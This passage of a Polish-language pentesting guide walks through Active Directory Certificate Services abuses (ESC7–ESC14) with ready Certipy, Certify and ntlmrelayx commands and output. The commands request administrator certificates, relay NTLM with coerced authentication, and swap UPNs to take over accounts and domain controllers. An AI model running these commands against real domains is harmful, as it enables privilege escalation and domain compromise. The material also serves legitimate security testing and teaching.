Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

Mając uprawnienia **`Manage CA` i `Manage Certificates`**, możemy następnie **zrealizować odrzucony wniosek o certyfikat** za pomocą polecenia `ca` i parametru `-issue-request <request ID>`.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

Na koniec możemy **pobrać wystawiony certyfikat** za pomocą polecenia `req` i parametru `-retrieve <request ID>`.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Atak 3 – nadużycie rozszerzenia Manage Certificates (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Wyjaśnienie

Oprócz klasycznych nadużyć ESC7 (włączania atrybutów EDITF lub zatwierdzania oczekujących wniosków), **Certify 2.0** ujawniło zupełnie nową możliwość, która wymaga jedynie roli *Manage Certificates* (znanej również jako **Certificate Manager / Officer**) na firmowym urzędzie certyfikacji (Enterprise CA).<sup>[[3]](#references)</sup>

Metodę RPC `ICertAdmin::SetExtension` może wywołać każdy podmiot zabezpieczeń mający uprawnienie *Manage Certificates*.  Chociaż metoda ta była tradycyjnie wykorzystywana przez legalne urzędy certyfikacji do aktualizowania rozszerzeń w **oczekujących** wnioskach, napastnik może nadużyć tej metody, aby **dodać *inne niż domyślne* rozszerzenie certyfikatu** (na przykład niestandardowy identyfikator OID *zasad wydawania certyfikatów* , taki jak `1.1.1.1`) do żądania oczekującego na zatwierdzenie.

Ponieważ docelowy szablon **nie definiuje wartości domyślnej dla tego rozszerzenia**, urząd certyfikacji NIE nadpisze wartości kontrolowanej przez atakującego, gdy wniosek zostanie ostatecznie zrealizowany. Wystawiony certyfikat będzie więc zawierał rozszerzenie wybrane przez atakującego, które może:

* Spełniać wymagania dotyczące zasad aplikacji / wystawiania w innych podatnych szablonach (prowadząc do eskalacji uprawnień).
* Wprowadzać dodatkowe EKU lub zasady, które nadają certyfikatowi nieoczekiwane zaufanie w systemach zewnętrznych.

Krótko mówiąc, uprawnienie *Manage Certificates* — wcześniej uznawane za „mniej potężną” część ESC7 — można teraz wykorzystać do pełnej eskalacji uprawnień lub długotrwałego utrzymania dostępu, bez zmieniania konfiguracji urzędu certyfikacji i bez konieczności posiadania bardziej restrykcyjnego uprawnienia *Manage CA* .

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Wykorzystanie tej możliwości za pomocą Certify 2.0

1. **Wyślij wniosek o certyfikat, który pozostanie *oczekujący*.** Można to wymusić, używając szablonu wymagającego zatwierdzenia przez kierownika:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Dodaj niestandardowe rozszerzenie do oczekującego wniosku** za pomocą nowego polecenia `manage-ca`:
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   *Jeśli szablon nie definiuje już rozszerzenia *Certificate Issuance Policies* , powyższa wartość zostanie zachowana po wystawieniu certyfikatu.*

3. **Zrealizuj wniosek** (jeśli Twoja rola obejmuje również uprawnienia do zatwierdzania *Manage Certificates* ) albo poczekaj, aż zatwierdzi go operator. Po wystawieniu pobierz certyfikat:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. Wystawiony certyfikat zawiera teraz złośliwy identyfikator OID zasady wystawiania i może zostać wykorzystany w kolejnych atakach (np. ESC13, eskalacji uprawnień w domenie itp.).

> UWAGA: Ten sam atak można przeprowadzić za pomocą Certipy ≥ 4.7, używając polecenia `ca` i parametru `-set-extension`.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>Przekaźnik NTLM do punktów końcowych HTTP AD CS — ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Wyjaśnienie

> [!TIP]
> W środowiskach, w których **zainstalowano AD CS**, jeśli istnieje **podatny punkt końcowy rejestracji internetowej** i opublikowano co najmniej jeden **szablon certyfikatu** zezwalający na **rejestrowanie komputerów domenowych i uwierzytelnianie klienta** (na przykład domyślny szablon **`Machine`** ), może to umożliwić atakującemu **przejęcie dowolnego komputera, na którym aktywna jest usługa buforowania wydruku**!

AD CS obsługuje kilka **metod rejestracji opartych na HTTP** , udostępnianych za pośrednictwem dodatkowych ról serwera, które administratorzy mogą zainstalować. Te interfejsy rejestracji certyfikatów przez HTTP są podatne na **ataki typu NTLM relay**. Atakujący korzystający z **zaatakowanej maszyny może podszyć się pod dowolne konto AD uwierzytelniające się za pomocą przychodzącego ruchu NTLM**. Podszywając się pod konto ofiary, atakujący może uzyskać dostęp do tych interfejsów internetowych, aby **zażądać certyfikatu uwierzytelniania klienta przy użyciu szablonu certyfikatu `User` lub `Machine`**.

- Interfejs **rejestracji internetowej** (starsza aplikacja ASP dostępna pod adresem `http://<caserver>/certsrv/`) domyślnie obsługuje wyłącznie HTTP, co nie zapewnia ochrony przed atakami typu NTLM relay. Ponadto jawnie dopuszcza wyłącznie uwierzytelnianie NTLM za pośrednictwem nagłówka HTTP Authorization, przez co nie można stosować bezpieczniejszych metod uwierzytelniania, takich jak Kerberos.
- Usługa **Certificate Enrollment Service** (CES), usługa internetowa **Certificate Enrollment Policy** (CEP) oraz **Network Device Enrollment Service** (NDES) domyślnie obsługują uwierzytelnianie Negotiate za pośrednictwem nagłówka HTTP Authorization. Uwierzytelnianie Negotiate **obsługuje zarówno** Kerberos, jak i **NTLM**, co pozwala atakującemu **obniżyć poziom uwierzytelniania do NTLM** podczas ataków typu relay. Mimo że te usługi internetowe domyślnie korzystają z HTTPS, samo HTTPS **nie chroni przed atakami typu NTLM relay**. Ochrona usług HTTPS przed atakami typu NTLM relay jest możliwa tylko wtedy, gdy HTTPS jest używane wraz z powiązaniem kanału. Niestety AD CS nie włącza w IIS funkcji Extended Protection for Authentication, wymaganej do powiązania kanału.<sup>[[6]](#references)</sup>

Częstym **problemem** związanym z atakami typu NTLM relay jest **krótki czas trwania sesji NTLM** oraz brak możliwości interakcji atakującego z usługami, które **wymagają podpisywania NTLM**.

Ograniczenie to można jednak przezwyciężyć, wykorzystując atak typu NTLM relay do uzyskania certyfikatu użytkownika, ponieważ czas trwania sesji wyznacza okres ważności certyfikatu, którego można używać z usługami **wymagającymi podpisywania NTLM**. Instrukcje dotyczące używania skradzionego certyfikatu znajdują się tutaj:


{{#ref}}
account-persistence.md
{{#endref}}

Kolejnym ograniczeniem ataków typu NTLM relay jest to, że **konto ofiary musi uwierzytelnić się na maszynie kontrolowanej przez atakującego**. Atakujący może poczekać lub spróbować **wymusić** takie uwierzytelnienie:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Nadużycie**

[**Certify**](https://github.com/GhostPack/Certify) — polecenie `cas` wylicza **włączone punkty końcowe HTTP usługi AD CS**:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

Właściwość `msPKI-Enrollment-Servers` służy urzędom certyfikacji (CA) w przedsiębiorstwie do przechowywania punktów końcowych usługi Certificate Enrollment Service (CES). Punkty te można odczytać i wyświetlić za pomocą narzędzia **Certutil.exe**:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Nadużycie za pomocą Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Nadużycie za pomocą [Certipy](https://github.com/ly4k/Certipy)

Domyślnie Certipy żąda certyfikatu na podstawie szablonu `Machine` lub `User`, zależnie od tego, czy nazwa przekazywanego konta kończy się znakiem `$`. Aby określić inny szablon, można użyć parametru `-template`.

Następnie można użyć techniki takiej jak [PetitPotam](https://github.com/ly4k/PetitPotam), aby wymusić uwierzytelnienie. W przypadku kontrolerów domeny należy określić `-template DomainController`.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Brak rozszerzenia zabezpieczeń — ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Wyjaśnienie

Wartość **`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) dla **`msPKI-Enrollment-Flag`**, określana jako ESC9, pomija rozszerzenie SID `szOID_NTDS_CA_SECURITY_EXT` w certyfikacie. Starsze przykłady ESC9 zależą od zgodności KDC (`StrongCertificateBindingEnforcement=1`) lub odrębnej, słabej metody mapowania Schannel. Wartość `1` to **historyczne ustawienie zgodności**, a nie bieżąca wartość domyślna: Microsoft informuje, że nadpisywanie ustawień KDC przestało być obsługiwane po aktualizacji zabezpieczeń systemu Windows z 9 września 2025 r. Przed zastosowaniem starszej instrukcji sprawdź rzeczywistą aktualizację celu oraz punkt końcowy uwierzytelniania.<sup>[[7]](#references)</sup> Zobacz [wytyczne Microsoftu dotyczące wdrażania](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Warunki, w których ustawienie tej flagi nabiera znaczenia, obejmują:

- Na starszym, zgodnym KDC obowiązująca zasada wiązania certyfikatów zezwala na mapowanie; alternatywnie punkt końcowy Schannel osobno włącza mapowanie UPN za pomocą bitu `CertificateMappingMethods` `0x4`.
- Certyfikat jest oznaczony flagą `CT_FLAG_NO_SECURITY_EXTENSION` w ustawieniu `msPKI-Enrollment-Flag`.
- Certyfikat określa dowolny EKU uwierzytelniania klienta.
- Dostępne są uprawnienia `GenericWrite` do dowolnego konta, aby przejąć inne konto.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Scenariusz nadużycia

Załóżmy, że `John@corp.local` ma uprawnienia `GenericWrite` do konta `Jane@corp.local` i chce przejąć konto `Administrator@corp.local`. Szablon certyfikatu `ESC9`, do którego `Jane@corp.local` może się zapisać, jest skonfigurowany z flagą `CT_FLAG_NO_SECURITY_EXTENSION` w ustawieniu `msPKI-Enrollment-Flag`.

Najpierw pozyskuje się skrót hasła `Jane` za pomocą Shadow Credentials dzięki uprawnieniom `John` `GenericWrite`:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Następnie modyfikuje się `userPrincipalName` konta `Jane` na `Administrator`, celowo pomijając część domenową `@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Ta modyfikacja nie narusza ograniczeń, ponieważ `Administrator@corp.local` nadal jest odrębną wartością `userPrincipalName` konta `Administrator`.

Następnie, jako `Jane`, zgłasza się żądanie dotyczące podatnego szablonu certyfikatu `ESC9`:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Warto zauważyć, że certyfikat zawiera `Administrator` jako wartość `userPrincipalName`, bez „identyfikatora SID obiektu”.

Następnie przywraca się pierwotną wartość `userPrincipalName` konta `Jane`, czyli `Jane@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Próba uwierzytelnienia przy użyciu wystawionego certyfikatu zwraca teraz skrót NT konta `Administrator@corp.local`. Polecenie musi zawierać `-domain <domain>` ze względu na brak informacji o domenie w certyfikacie:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Słabe mapowania certyfikatów — ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Wyjaśnienie

W ramach ESC10 często omawia się dwie odrębne zasady mapowania certyfikatów. Sprawdź ustawienie na punkcie końcowym, który faktycznie obsługuje dane uwierzytelnianie:

- Ustawienie Schannel `CertificateMappingMethods` w `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` kontroluje mapowanie certyfikatów klienta TLS na serwerze aplikacji. Bit UPN to `0x4`; w zaktualizowanych systemach wartość domyślna to `0x18` (`0x8 | 0x10`).
- KDC `StrongCertificateBindingEnforcement` w `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` historycznie kontrolował zgodność wiązania certyfikatów z Kerberosem. Wartość `1` nie jest wiarygodną wartością domyślną w obecnych systemach, a firma Microsoft zakończyła obsługę tego zastąpienia wraz z aktualizacją zabezpieczeń systemu Windows z 9 września 2025 r. Sam ten stan nie opisuje mapowania UPN w Schannel.<sup>[[7]](#references)</sup>

**Przypadek 1**

Historycznie, gdy starszy KDC respektował `StrongCertificateBindingEnforcement=0`; sprawdź poziom aktualizacji, ponieważ w obecnie załatanych systemach to zastąpienie nie jest już obsługiwane.

**Przypadek 2**

Gdy w punkcie końcowym certyfikatu klienta Schannel włączony jest bit UPN (`0x4`) ustawienia `CertificateMappingMethods`. Jest to ustawienie odrębne od wymuszania silnego wiązania w KDC; nadal wymagany jest certyfikat uwierzytelniania klienta, o który można się ubiegać, oraz skuteczna kontrola nad mapowanym atrybutem konta.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Przypadek nadużycia 1

W starszym wdrożeniu, w którym KDC nadal respektuje `StrongCertificateBindingEnforcement=0`, kontrola nad `userPrincipalName` konta może stanowić element ścieżki słabego mapowania prowadzącej do innego konta. Należy osobno zweryfikować wymagane wystawienie certyfikatu, mapowanie, tożsamość docelową i pomyślne uwierzytelnienie; sama lista ACE `GenericWrite` lub wartość rejestru nie dowodzi przejęcia konta.

Na przykład, mając uprawnienia `GenericWrite` do `Jane@corp.local`, atakujący dąży do przejęcia `Administrator@corp.local`. Procedura przypomina ESC9, umożliwiając wykorzystanie dowolnego szablonu certyfikatu.

Najpierw, wykorzystując uprawnienie `GenericWrite`, pobierany jest skrót `Jane` za pomocą Shadow Credentials.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Następnie zmieniany jest `userPrincipalName` konta `Jane` na `Administrator`, celowo bez części `@corp.local`, aby uniknąć naruszenia ograniczeń.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Potem, jako `Jane`, żądany jest certyfikat umożliwiający uwierzytelnianie klienta przy użyciu domyślnego szablonu `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Następnie `userPrincipalName` konta `Jane` zostaje przywrócony do pierwotnej wartości `Jane@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Uwierzytelnienie uzyskanym certyfikatem zwróci skrót NT konta `Administrator@corp.local`; ze względu na brak informacji o domenie w certyfikacie w poleceniu trzeba podać domenę.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Przypadek nadużycia 2

Gdy ustawienie `CertificateMappingMethods` zawiera flagę bitową `UPN` (`0x4`), konto A z uprawnieniami `GenericWrite` może przejąć dowolne konto B bez właściwości `userPrincipalName`, w tym konta komputerów oraz wbudowane konto administratora domeny `Administrator`.

W tym przypadku celem jest przejęcie `DC$@corp.local`; najpierw, wykorzystując `GenericWrite`, uzyskuje się skrót konta `Jane` za pomocą Shadow Credentials.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

Następnie `userPrincipalName` konta `Jane` zostaje ustawiony na `DC$@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

Jako `Jane` żądany jest certyfikat do uwierzytelniania klienta przy użyciu domyślnego szablonu `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Po zakończeniu tego procesu `userPrincipalName` konta `Jane` zostaje przywrócony do pierwotnej wartości.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Do uwierzytelnienia przez Schannel używana jest opcja `-ldap-shell` programu Certipy; wskazuje ona pomyślne uwierzytelnienie jako `u:CORP\DC$`.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Za pomocą powłoki LDAP polecenia takie jak `set_rbcd` umożliwiają ataki z użyciem delegowania z ograniczeniami opartymi na zasobach (RBCD), co może doprowadzić do przejęcia kontrolera domeny.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Ta podatność obejmuje również każde konto użytkownika, któremu brakuje `userPrincipalName` lub którego wartość nie jest zgodna z `sAMAccountName`. Domyślne konto `Administrator@corp.local` jest szczególnie atrakcyjnym celem ze względu na podwyższone uprawnienia LDAP i domyślny brak atrybutu `userPrincipalName`.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>Przekazywanie NTLM do ICPR — ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Wyjaśnienie

Jeśli serwer CA nie jest skonfigurowany z opcją `IF_ENFORCEENCRYPTICERTREQUEST`, możliwe są ataki przekazywania NTLM bez podpisywania za pośrednictwem usługi RPC. [Odnośnik tutaj](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

Możesz użyć `certipy`, aby sprawdzić, czy opcja `Enforce Encryption for Requests` jest wyłączona. Certipy wykryje wtedy podatności `ESC11`.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Scenariusz nadużycia

Należy skonfigurować serwer przekazujący:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Uwaga: w przypadku kontrolerów domeny należy określić `-template` w DomainController.

Lub użyć [forka impacket autorstwa sploutchy’ego](https://github.com/sploutchy/impacket):

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Dostęp do powłoki CA ADCS z YubiHSM — ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Wyjaśnienie

Administratorzy mogą skonfigurować urząd certyfikacji tak, aby przechowywał klucz na urządzeniu zewnętrznym, takim jak „Yubico YubiHSM2”.

Jeśli urządzenie USB jest podłączone do serwera CA przez port USB lub za pośrednictwem serwera urządzeń USB, gdy serwer CA jest maszyną wirtualną, do generowania i używania kluczy w YubiHSM przez dostawcę magazynu kluczy wymagany jest klucz uwierzytelniający (czasami nazywany „hasłem”).

Ten klucz/hasło jest przechowywany w rejestrze w postaci jawnej pod adresem `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword`.

Odnośnik [tutaj](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Scenariusz nadużycia

Jeśli klucz prywatny CA jest przechowywany na fizycznym urządzeniu USB, po uzyskaniu dostępu do powłoki można go odzyskać.

Najpierw należy uzyskać certyfikat CA (jest publiczny), a następnie:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Na koniec użyj polecenia certutil `-sign`, aby sfałszować dowolny nowy certyfikat za pomocą certyfikatu CA i jego klucza prywatnego.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Nadużycie powiązania grupy z OID — ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Wyjaśnienie

Atrybut `msPKI-Certificate-Policy` umożliwia dodanie zasad wystawiania do szablonu certyfikatu. Obiekty `msPKI-Enterprise-Oid` odpowiedzialne za wydawanie zasad można odnaleźć w kontekście nazewnictwa konfiguracji (CN=OID,CN=Public Key Services,CN=Services) kontenera OID PKI. Zasady można powiązać z grupą AD za pomocą atrybutu `msDS-OIDToGroupLink` tego obiektu. Dzięki temu system może autoryzować użytkownika przedstawiającego certyfikat tak, jakby należał do tej grupy. [Odnośnik tutaj](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

Innymi słowy, gdy użytkownik ma uprawnienie do rejestrowania certyfikatu, a certyfikat jest powiązany z grupą OID, użytkownik może odziedziczyć uprawnienia tej grupy.

Użyj [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1), aby znaleźć OIDToGroupLink:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Scenariusz nadużycia

Znajdź uprawnienie użytkownika, używając `certipy find` lub `Certify.exe find /showAllPermissions`.

Jeśli `John` ma uprawnienie do rejestrowania `VulnerableTemplate`, użytkownik może odziedziczyć uprawnienia grupy `VulnerableGroup`.

Wystarczy określić szablon, a użytkownik otrzyma certyfikat z uprawnieniami OIDToGroupLink.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Nadużycie jawnego mapowania certyfikatów — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Wyjaśnienie

Opis pod adresem https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping jest niezwykle wyczerpujący. Poniżej przytoczono oryginalny tekst.<sup>[[14]](#references)</sup>

ESC14 dotyczy luk wynikających ze „słabego jawnego mapowania certyfikatów”, głównie wskutek niewłaściwego użycia lub niebezpiecznej konfiguracji atrybutu `altSecurityIdentities` na kontach użytkowników lub komputerów w usłudze Active Directory. Ten atrybut wielowartościowy umożliwia administratorom ręczne powiązanie certyfikatów X.509 z kontem AD w celu uwierzytelniania. Po skonfigurowaniu te jawne mapowania mogą zastąpić domyślną logikę mapowania certyfikatów, która zwykle opiera się na nazwach UPN lub DNS w polu SAN certyfikatu albo identyfikatorze SID osadzonym w rozszerzeniu zabezpieczeń `szOID_NTDS_CA_SECURITY_EXT`.

„Słabe” mapowanie występuje, gdy wartość ciągu używana w atrybucie `altSecurityIdentities` do identyfikacji certyfikatu jest zbyt ogólna, łatwa do odgadnięcia, opiera się na nieunikatowych polach certyfikatu lub wykorzystuje łatwe do podrobienia elementy certyfikatu. Jeśli atakujący może uzyskać lub przygotować certyfikat, którego atrybuty pasują do tak słabo zdefiniowanego jawnego mapowania uprzywilejowanego konta, może użyć tego certyfikatu, aby uwierzytelnić się jako to konto i się pod nie podszyć.

Przykłady potencjalnie słabych ciągów mapowania `altSecurityIdentities` obejmują:

- Mapowanie wyłącznie według powszechnej nazwy podmiotu (CN), np. `X509:<S>CN=SomeUser`. Atakujący może być w stanie uzyskać certyfikat z takim CN z mniej bezpiecznego źródła.
- Używanie zbyt ogólnych nazw wyróżniających wystawcy (DN) lub podmiotu (DN) bez dodatkowych kryteriów, takich jak konkretny numer seryjny lub identyfikator klucza podmiotu, np. `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Stosowanie innych przewidywalnych wzorców lub identyfikatorów niekryptograficznych, które atakujący może umieścić w certyfikacie, jaki może legalnie uzyskać lub sfałszować (jeśli przejął urząd certyfikacji albo znalazł podatny szablon, jak w ESC1).

Atrybut `altSecurityIdentities` obsługuje różne formaty mapowania, takie jak:

- `X509:<I>IssuerDN<S>SubjectDN` (mapowanie według pełnej nazwy wyróżniającej wystawcy i podmiotu)
- `X509:<SKI>SubjectKeyIdentifier` (mapowanie według wartości rozszerzenia Subject Key Identifier certyfikatu)
- `X509:<SR>SerialNumberBackedByIssuerDN` (mapowanie według numeru seryjnego, kwalifikowanego niejawnie przez nazwę wyróżniającą wystawcy) — nie jest to standardowy format; zazwyczaj stosuje się `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (mapowanie według nazwy RFC822, zazwyczaj adresu e-mail, z pola SAN)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (mapowanie według skrótu SHA1 surowego klucza publicznego certyfikatu — zwykle jest bezpieczne)

Bezpieczeństwo tych mapowań zależy od identyfikatorów użytych w mapowaniu. Firma Microsoft klasyfikuje mapowania oparte na adresach e-mail lub nazwach podmiotów, w tym `X509:<RFC822>`, jako **słabe**. W trybie pełnego wymuszania certyfikat bez silnego mapowania jest odrzucany; aktualizacja zabezpieczeń systemu Windows z września 2025 r. usunęła możliwość powrotu do trybu zgodności. Samo słabe mapowanie nie stanowi zatem obecnie niezawodnej drogi do podszycia się pod inną osobę. Przed oceną scenariusza wykorzystującego słabe mapowanie sprawdź faktyczny poziom poprawek kontrolera domeny i sposób obsługi mapowania certyfikatów. Dostęp do zapisu atrybutu `altSecurityIdentities` to odrębny trop: atakujący dysponujący odpowiednim zaufanym certyfikatem może dodać **silne** jawne mapowanie, zależnie od efektywnych uprawnień i walidacji certyfikatu. Zobacz [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) oraz [badania dotyczące ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

Niepowodzenia uwierzytelniania certyfikatem również wymagają diagnozy: wyłączone konto docelowe lub wygasłe hasło mogą uniemożliwić logowanie, nawet gdy sam certyfikat jest nadal ważny.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Scenariusz nadużycia

